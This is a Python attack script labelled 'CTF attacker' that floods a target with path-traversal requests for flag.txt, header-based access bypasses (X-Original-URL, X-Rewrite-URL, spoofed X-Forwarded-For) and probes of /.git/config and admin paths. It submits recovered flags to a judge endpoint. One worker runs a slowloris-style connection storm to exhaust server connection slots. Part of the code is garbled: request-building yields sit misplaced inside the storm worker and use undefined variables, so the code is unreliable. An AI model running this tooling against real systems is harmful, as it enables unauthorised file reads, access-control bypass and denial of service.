#!/usr/bin/env python3
from __future__ import annotations

import argparse
import concurrent.futures
import json
import os
import random
import re
import socket
import string
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass
from typing import Iterable


FLAG_RE = re.compile(r"(?:flag|FLAG)\{[^{}\n\r]{4,200}\}")
ASSET_FOCUS_PATHS = [
    "/asset?name=readme.txt",
    "/asset?name=../flag.txt",
    "/asset?name=..%2Fflag.txt",
    "/asset?name=..%252Fflag.txt",
    "/asset?name=%2e%2e/flag.txt",
    "/asset?name=%2e%2e%2fflag.txt",
    "/asset?name=public/../flag.txt",
    "/asset?name=public%2F..%2Fflag.txt",
    "/asset?name=..%2f..%2fflag.txt",
]
DEFAULT_PATHS = [
    "/",
    "/health",
    "/echo",
    "/status",
    "/flag",
    "/secret",
    "/admin",
    "/debug",
    "/metrics",
    "/api/flag",
    "/api/debug",
    "/robots.txt",
    "/.git/config",
    "/favicon.ico",
]

FOCUSED_QUERY_PATHS = [
    *ASSET_FOCUS_PATHS,
]

LEGACY_QUERY_PATHS = [
    "/echo?msg=flag",
    "/echo?msg=debug",
    "/echo?q=flag",
    "/echo?probe=flag",
    "/admin?mode=debug",
    "/metrics?full=1",
    "/?flag=1",
]


@dataclass(frozen=True)
class Target:
    scheme: str
    host: str
    port: int
    base_path: str

    @property
    def netloc(self) -> str:
        return f"{self.host}:{self.port}"

    def url(self, path: str) -> str:
        if not path.startswith("/"):
            path = "/" + path
        if self.base_path and self.base_path != "/":
            path = self.base_path.rstrip("/") + path
        return f"{self.scheme}://{self.netloc}{path}"


@dataclass(frozen=True)
class AttackConfig:
    timeout: float
    workers: int
    burst_width: int
    raw_probe_ratio: float
    header_probe_ratio: float
    burst_ratio: float
    retry_budget: int
    focus_paths: tuple[str, ...]
    extra_paths: tuple[str, ...]


def read_env_int(name: str, default: int) -> int:
    try:
        return int(os.environ.get(name, str(default)))
    except ValueError:
        return default


def read_env_float(name: str, default: float) -> float:
    try:
        return float(os.environ.get(name, str(default)))
    except ValueError:
        return default


def clamp(value: float, low: float, high: float) -> float:
    return max(low, min(high, value))


def read_csv(raw: str | None) -> tuple[str, ...]:
    if not raw:
        return ()
    return tuple(item.strip() for item in raw.split(",") if item.strip())


def unique_paths(paths: Iterable[str]) -> list[str]:
    seen: set[str] = set()
    result: list[str] = []
    for path in paths:
        cleaned = path.strip()
        if not cleaned:
            continue
        if not cleaned.startswith("/"):
            cleaned = "/" + cleaned
        if cleaned in seen:
            continue
        seen.add(cleaned)
        result.append(cleaned)
    return result


def parse_target(raw: str) -> Target:
    if "://" not in raw:
        raw = "http://" + raw
    parsed = urllib.parse.urlsplit(raw)
    scheme = parsed.scheme or "http"
    host = parsed.hostname or "127.0.0.1"
    port = parsed.port or (443 if scheme == "https" else 80)
    base_path = parsed.path or "/"
    return Target(scheme=scheme, host=host, port=port, base_path=base_path)


def build_opener() -> urllib.request.OpenerDirector:
    opener = urllib.request.build_opener()
    opener.addheaders = [
        ("User-Agent", "ctf-attacker/2.0"),
        ("Accept", "*/*"),
        ("Connection", "close"),
    ]
    return opener


def rand_token(n: int = 8) -> str:
    alphabet = string.ascii_letters + string.digits
    return "".join(random.choice(alphabet) for _ in range(n))


def should_use_connection_storm(config: AttackConfig) -> bool:
    return config.workers >= 20 and config.burst_width >= 10


def build_config(args: argparse.Namespace) -> AttackConfig:
    focus_map = {
        "default": (),
        "info": ("/", "/health", "/status", "/robots.txt"),
        "admin": ("/admin", "/debug", "/metrics", "/api/debug"),
        "secrets": ("/flag", "/secret", "/api/flag"),
        "filesystem": ("/.git/config", "/favicon.ico", "/robots.txt"),
        "all": tuple(DEFAULT_PATHS),
    }

    env_focus = os.environ.get("ATTACK_FOCUS", "default").strip().lower()
    focus_paths = tuple(unique_paths(args.focus_paths or focus_map.get(env_focus, ())))
    extra_paths = tuple(unique_paths(args.extra_paths or read_csv(os.environ.get("ATTACK_EXTRA_PATHS"))))

    timeout = args.timeout if args.timeout is not None else read_env_float("ATTACK_TIMEOUT", 2.5)
    workers = args.workers if args.workers is not None else read_env_int("ATTACK_WORKERS", 8)
    burst_width = args.burst_width if args.burst_width is not None else read_env_int("ATTACK_BURST_WIDTH", 4)
    raw_probe_ratio = args.raw_probe_ratio if args.raw_probe_ratio is not None else read_env_float("ATTACK_RAW_PROBE_RATIO", 0.20)
    header_probe_ratio = args.header_probe_ratio if args.header_probe_ratio is not None else read_env_float("ATTACK_HEADER_PROBE_RATIO", 0.25)
    burst_ratio = args.burst_ratio if args.burst_ratio is not None else read_env_float("ATTACK_BURST_RATIO", 0.25)
    retry_budget = args.retry_budget if args.retry_budget is not None else read_env_int("ATTACK_RETRY_BUDGET", 6)

    return AttackConfig(
        timeout=round(clamp(timeout, 0.5, 8.0), 2),
        workers=max(1, min(32, workers)),
        burst_width=max(1, min(16, burst_width)),
        raw_probe_ratio=clamp(raw_probe_ratio, 0.0, 1.0),
        header_probe_ratio=clamp(header_probe_ratio, 0.0, 1.0),
        burst_ratio=clamp(burst_ratio, 0.0, 1.0),
        retry_budget=max(1, min(20, retry_budget)),
        focus_paths=focus_paths,
        extra_paths=extra_paths,
    )


def make_payloads() -> list[tuple[str, dict[str, str], bytes]]:
    token = rand_token(12)
    return [
        ("GET", {}, b""),
        ("HEAD", {"X-Forwarded-For": "127.0.0.1"}, b""),
        ("OPTIONS", {"X-Original-URL": "/flag"}, b""),
        ("POST", {"Content-Type": "application/x-www-form-urlencoded"}, f"q={token}".encode()),
        ("POST", {"Content-Type": "application/json"}, json.dumps({"q": token, "probe": True}).encode()),
        ("GET", {"X-Rewrite-URL": "/flag"}, b""),
    ]


def score_flag_text(text: str) -> list[str]:
    found = FLAG_RE.findall(text)
    if found:
        return found
    if "flag" in text.lower():
        return re.findall(r"[A-Za-z0-9_]{12,}\{[^{}\n\r]{4,200}\}", text)
    return []


def try_submit_flag(
    submit_url: str,
    flag: str,
    opener: urllib.request.OpenerDirector,
    timeout: float,
) -> bool:
    try:
        body = json.dumps({"flag": flag}).encode()
        req = urllib.request.Request(
            submit_url,
            data=body,
            method="POST",
            headers={"Content-Type": "application/json"},
        )
        with opener.open(req, timeout=timeout) as resp:
            resp.read()
        return True
    except Exception:
        try:
            data = urllib.parse.urlencode({"flag": flag}).encode()
            req = urllib.request.Request(
                submit_url,
                data=data,
                method="POST",
                headers={"Content-Type": "application/x-www-form-urlencoded"},
            )
            with opener.open(req, timeout=timeout) as resp:
                resp.read()
            return True
        except Exception:
            return False


def submit_candidates(
    submit_url: str,
    candidates: Iterable[str],
    opener: urllib.request.OpenerDirector,
    timeout: float,
    submitted: set[str],
    state_lock: threading.Lock,
) -> int:
    submitted_count = 0
    for candidate in candidates:
        with state_lock:
            if candidate in submitted:
                continue
            submitted.add(candidate)
        if try_submit_flag(submit_url, candidate, opener, timeout):
            submitted_count += 1
    return submitted_count


def fetch(
    opener: urllib.request.OpenerDirector,
    url: str,
    method: str,
    headers: dict[str, str],
    body: bytes,
    timeout: float,
) -> tuple[int, str, dict[str, str]]:
    req = urllib.request.Request(url, data=body if method in {"POST", "PUT", "PATCH"} else None, method=method)
    for key, value in headers.items():
        req.add_header(key, value)
    with opener.open(req, timeout=timeout) as resp:
        raw = resp.read(64_000)
        charset = resp.headers.get_content_charset() or "utf-8"
        text = raw.decode(charset, errors="replace")
        return resp.status, text, dict(resp.headers.items())


def raw_probe(host: str, port: int, request_text: str, timeout: float) -> str:
    data = request_text.encode("utf-8", errors="ignore")
    with socket.create_connection((host, port), timeout=timeout) as sock:
        sock.settimeout(timeout)
        sock.sendall(data)
        chunks = []
        while True:
            try:
                piece = sock.recv(4096)
            except socket.timeout:
                break
            if not piece:
                break
            chunks.append(piece)
            if len(b"".join(chunks)) > 64_000:
                break
        return b"".join(chunks).decode("utf-8", errors="replace")


def build_path_pool(target: Target, config: AttackConfig) -> list[str]:
    pool = list(FOCUSED_QUERY_PATHS)
    pool.extend(LEGACY_QUERY_PATHS)
    pool.extend(DEFAULT_PATHS)
    pool.extend(config.focus_paths)
    pool.extend(config.extra_paths)
    if target.base_path and target.base_path != "/":
        base = target.base_path.rstrip("/")
        pool.extend(
            [
                base,
                f"{base}/health",
                f"{base}/echo",
                *[f"{base}{path}" for path in ASSET_FOCUS_PATHS],
                f"{base}/echo?msg=flag",
                f"{base}/echo?msg=debug",
            ]
        )
    paths = unique_paths(pool)
    query_paths = [path for path in paths if "?" in path]
    plain_paths = [path for path in paths if "?" not in path]
    return query_paths + plain_paths


def split_path_pool(path_pool: list[str]) -> tuple[list[str], list[str]]:
    query_paths = [path for path in path_pool if "?" in path]
    plain_paths = [path for path in path_pool if "?" not in path]
    return query_paths, plain_paths


def fuzz_path(path_pool: list[str], query_bias: float = 0.7) -> str:
    query_paths, plain_paths = split_path_pool(path_pool)
    pick_query = bool(query_paths) and random.random() < query_bias
    base = random.choice(query_paths if pick_query else (plain_paths or query_paths or path_pool))
    weird = random.choice(["", "%2f", "%2e", "..", "%00"])
    path, has_query, query = base.partition("?")
    if has_query:
        if "msg=" in query or "name=" in query:
            # Preserve stable /echo and /asset probes; only fuzz around non-msg/name query paths.
            return base
        path = path + weird
        suffix = random.choice(["", f"&nonce={rand_token(6)}", f"&{rand_token(3)}={rand_token(6)}"])
        return f"{path}?{query}{suffix}"
    path = path + weird
    suffix = random.choice(
        [
            "",
            "/",
            f"?q={rand_token(4)}",
            f"?{rand_token(3)}={rand_token(6)}",
        ]
    )
    return path + suffix


def choose_probe_path(path_pool: list[str], query_bias: float = 0.8) -> str:
    query_paths, plain_paths = split_path_pool(path_pool)
    if query_paths and random.random() < query_bias:
        asset_paths = [path for path in query_paths if "name=" in path]
        if asset_paths:
            return random.choice(asset_paths)
        msg_paths = [path for path in query_paths if "msg=" in path]
        return random.choice(msg_paths or query_paths)
    if plain_paths:
        return random.choice(plain_paths)
    return random.choice(path_pool)


def build_raw_requests(target: Target, config: AttackConfig) -> Iterable[str]:
    q = urllib.parse.quote("../" * random.randint(1, 4) + "flag")
    asset_paths = unique_paths(ASSET_FOCUS_PATHS)
    general_paths = unique_paths(
        [
            "/",
            "/echo",
            "/echo?msg=flag",
            "/echo?msg=debug",
            "/flag",
            "/secret",
            "/admin",
            "/debug",
            f"/{q}",
            f"/?q={q}",
            f"/..%2f..%2fflag",
            f"/%2e%2e/%2e%2e/flag",
            *config.focus_paths,
            *config.extra_paths,
        ]
    )
    path = random.choice(asset_paths if random.random() < 0.75 else (general_paths or asset_paths))
    host = target.netloc
    body = rand_token(32)
    yield (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "User-Agent: ctf-attacker/2.0\r\n"
        "Connection: close\r\n"
        "X-Forwarded-For: 127.0.0.1\r\n"
        "\r\n"
    )


def hold_slot_worker(target: Target, deadline: float, worker_id: int, config: AttackConfig) -> None:
    # Connection-storm variant of slot pressure: open a fresh half-open /health
    # request, keep it alive for only a few tens of milliseconds, then reconnect.
    # This keeps the active-connection cap hot even when a single drip window is
    # too short to nurse one socket through to completion.
    connect_timeout = min(config.timeout, 0.2)
    socket_timeout = min(config.timeout, 0.05)
    storm_window = 0.03
    storm_pause = 0.008
    host = target.netloc
    seq = 0

    while time.time() < deadline:
        try:
            with socket.create_connection((target.host, target.port), timeout=connect_timeout) as sock:
                sock.settimeout(socket_timeout)
                try:
                    sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                except OSError:
                    pass
                sock.sendall(
                    (
                        "GET /health HTTP/1.1\r\n"
                        f"Host: {host}\r\n"
                        "User-Agent: ctf-attacker/2.0\r\n"
                        f"X-Reconnect-{worker_id}: {rand_token(12)}\r\n"
                    ).encode("utf-8")
                )
                opened_at = time.time()
                while time.time() < deadline and time.time() - opened_at < storm_window:
                    time.sleep(storm_pause)
                    try:
                        sock.sendall(f"X-Reconnect-Hop-{worker_id}-{seq}: {rand_token(10)}\r\n".encode("utf-8"))
                    except (BrokenPipeError, ConnectionResetError, OSError, socket.timeout):
                        break
                    seq += 1
        except Exception:
            time.sleep(0.003)
    yield (
        f"POST {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "User-Agent: ctf-attacker/2.0\r\n"
        "Connection: close\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        f"Content-Length: {len(body)}\r\n"
        "\r\n"
        f"{body}"
    )
    yield (
        f"GET {path} HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        "X-Original-URL: /flag\r\n"
        "X-Rewrite-URL: /flag\r\n"
        "Connection: close\r\n"
        "\r\n"
    )


def worker(
    target: Target,
    submit_url: str,
    deadline: float,
    opener: urllib.request.OpenerDirector,
    state_lock: threading.Lock,
    submitted: set[str],
    stats: dict[str, int],
    config: AttackConfig,
) -> None:
    path_pool = build_path_pool(target, config)
    miss_streak = 0

    while time.time() < deadline:
        mode = random.random()
        try:
            if mode < config.raw_probe_ratio:
                for raw_request in build_raw_requests(target, config):
                    text = raw_probe(target.host, target.port, raw_request, config.timeout)
                    with state_lock:
                        stats["raw_probes"] += 1
                    matched = submit_candidates(
                        submit_url,
                        score_flag_text(text),
                        opener,
                        config.timeout,
                        submitted,
                        state_lock,
                    )
                    miss_streak = 0 if matched else miss_streak + 1
            elif mode < config.raw_probe_ratio + config.header_probe_ratio:
                path = choose_probe_path(path_pool, query_bias=0.85)
                method, headers, body = random.choice(make_payloads())
                headers = dict(headers)
                headers["X-Forwarded-For"] = "127.0.0.1"
                if random.random() < 0.5:
                    headers["X-Original-URL"] = random.choice(["/flag", "/secret", "/admin", "/debug"])
                if random.random() < 0.5:
                    headers["X-Rewrite-URL"] = random.choice(["/flag", "/debug"])
                if random.random() < 0.35:
                    headers["X-Forwarded-Host"] = target.netloc
                status, text, hdrs = fetch(opener, target.url(path), method, headers, body, config.timeout)
                with state_lock:
                    stats["responses"] += 1
                    if status >= 500:
                        stats["errors_5xx"] += 1
                matched = submit_candidates(
                    submit_url,
                    score_flag_text(text + "\n" + "\n".join(f"{k}: {v}" for k, v in hdrs.items())),
                    opener,
                    config.timeout,
                    submitted,
                    state_lock,
                )
                miss_streak = 0 if matched else miss_streak + 1
            elif mode < config.raw_probe_ratio + config.header_probe_ratio + config.burst_ratio:
                width = min(16, max(1, config.burst_width + (1 if miss_streak >= config.retry_budget else 0)))
                paths = [choose_probe_path(path_pool, query_bias=0.85) for _ in range(width)]
                with concurrent.futures.ThreadPoolExecutor(max_workers=width) as pool:
                    futures = []
                    for path in paths:
                        method, headers, body = random.choice(make_payloads())
                        headers = dict(headers)
                        if random.random() < 0.5:
                            headers["X-Forwarded-For"] = "127.0.0.1"
                        futures.append(pool.submit(fetch, opener, target.url(path), method, headers, body, config.timeout))
                    for future in concurrent.futures.as_completed(futures, timeout=config.timeout * 2):
                        try:
                            status, text, hdrs = future.result()
                            with state_lock:
                                stats["responses"] += 1
                                if status >= 500:
                                    stats["errors_5xx"] += 1
                            matched = submit_candidates(
                                submit_url,
                                score_flag_text(text + "\n" + "\n".join(f"{k}: {v}" for k, v in hdrs.items())),
                                opener,
                                config.timeout,
                                submitted,
                                state_lock,
                            )
                            miss_streak = 0 if matched else miss_streak + 1
                        except Exception:
                            with state_lock:
                                stats["exceptions"] += 1
                            miss_streak += 1
            else:
                path = choose_probe_path(path_pool, query_bias=0.9)
                if "msg=" not in path and "name=" not in path and random.random() < 0.4:
                    path += ("&" if "?" in path else "?") + f"nonce={rand_token(6)}"
                method, headers, body = random.choice(make_payloads())
                headers = dict(headers)
                if random.random() < 0.3:
                    headers["Range"] = "bytes=0-999999"
                status, text, hdrs = fetch(opener, target.url(path), method, headers, body, config.timeout)
                with state_lock:
                    stats["responses"] += 1
                    if status >= 500:
                        stats["errors_5xx"] += 1
                matched = submit_candidates(
                    submit_url,
                    score_flag_text(text + "\n" + "\n".join(f"{k}: {v}" for k, v in hdrs.items())),
                    opener,
                    config.timeout,
                    submitted,
                    state_lock,
                )
                miss_streak = 0 if matched else miss_streak + 1

            if miss_streak >= config.retry_budget:
                path_pool = build_path_pool(
                    target,
                    AttackConfig(
                        timeout=config.timeout,
                        workers=config.workers,
                        burst_width=min(16, config.burst_width + 1),
                        raw_probe_ratio=config.raw_probe_ratio,
                        header_probe_ratio=config.header_probe_ratio,
                        burst_ratio=min(1.0, config.burst_ratio + 0.05),
                        retry_budget=config.retry_budget,
                        focus_paths=config.focus_paths,
                        extra_paths=tuple(unique_paths(list(config.extra_paths) + ASSET_FOCUS_PATHS)),
                    ),
                )
                miss_streak = 0
        except Exception:
            with state_lock:
                stats["exceptions"] += 1
            miss_streak += 1
            time.sleep(0.05)


def main() -> int:
    parser = argparse.ArgumentParser(description="CTF attacker")
    parser.add_argument("--target", required=True, help="Target service URL or host:port")
    parser.add_argument("--submit-url", required=True, help="Judge submission endpoint")
    parser.add_argument("--duration", type=float, default=60.0, help="Attack duration in seconds")
    parser.add_argument("--workers", type=int, default=None, help="Concurrent worker count")
    parser.add_argument("--timeout", type=float, default=None, help="Per-request timeout")
    parser.add_argument("--burst-width", type=int, default=None, help="Concurrent burst width")
    parser.add_argument("--raw-probe-ratio", type=float, default=None, help="Share of raw socket probes")
    parser.add_argument("--header-probe-ratio", type=float, default=None, help="Share of header-based probes")
    parser.add_argument("--burst-ratio", type=float, default=None, help="Share of burst probes")
    parser.add_argument("--retry-budget", type=int, default=None, help="Misses before reshuffling the path pool")
    parser.add_argument("--focus-paths", nargs="*", default=None, help="Explicit focus paths")
    parser.add_argument("--extra-paths", nargs="*", default=None, help="Extra paths to add to the pool")
    args = parser.parse_args()

    config = build_config(args)
    target = parse_target(args.target)
    opener = build_opener()
    submitted: set[str] = set()
    state_lock = threading.Lock()
    stats = {
        "responses": 0,
        "exceptions": 0,
        "errors_5xx": 0,
        "raw_probes": 0,
    }
    deadline = time.time() + max(1.0, args.duration)

    storm_mode = should_use_connection_storm(config)
    storm_workers = min(12, config.workers) if storm_mode else 0
    threads = []
    for worker_id in range(config.workers):
        if storm_mode and worker_id < storm_workers:
            target_fn = hold_slot_worker
            kwargs = {
                "target": target,
                "deadline": deadline,
                "worker_id": worker_id,
                "config": config,
            }
        else:
            target_fn = worker
            kwargs = {
                "target": target,
                "submit_url": args.submit_url,
                "deadline": deadline,
                "opener": opener,
                "state_lock": state_lock,
                "submitted": submitted,
                "stats": stats,
                "config": config,
            }
        threads.append(threading.Thread(target=target_fn, kwargs=kwargs, daemon=True))

    for thread in threads:
        thread.start()

    try:
        while time.time() < deadline:
            time.sleep(0.2)
    except KeyboardInterrupt:
        pass

    for thread in threads:
        thread.join(timeout=0.2)

    print(
        json.dumps(
            {
                "target": target.url("/"),
                "stats": stats,
                "submitted": len(submitted),
                "config": {
                    "workers": config.workers,
                    "timeout": config.timeout,
                    "burst_width": config.burst_width,
                    "raw_probe_ratio": config.raw_probe_ratio,
                    "header_probe_ratio": config.header_probe_ratio,
                    "burst_ratio": config.burst_ratio,
                    "retry_budget": config.retry_budget,
                    "focus_paths": list(config.focus_paths),
                    "extra_paths": list(config.extra_paths),
                },
            },
            ensure_ascii=False,
        )
    )
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
